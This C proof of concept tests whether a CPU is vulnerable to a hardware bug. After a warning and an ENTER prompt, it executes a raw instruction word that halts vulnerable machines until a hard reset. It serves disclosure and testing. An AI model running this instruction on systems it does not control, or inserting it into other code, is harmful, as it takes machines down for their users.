#include <stdio.h>

int main() {
    printf("WARNING: Are you sure that you want to halt the CPU? The machine requires a hard reset afterwards. Press ENTER to continue.\n");
    getchar();

    printf("Running the PoC... On vulnerable machines this should be the last thing you see. On non-vulnerable machines this will SIGILL.\n");
    fflush(stdout);

    asm volatile(".fill 1, 4, 0x20b00087");
}
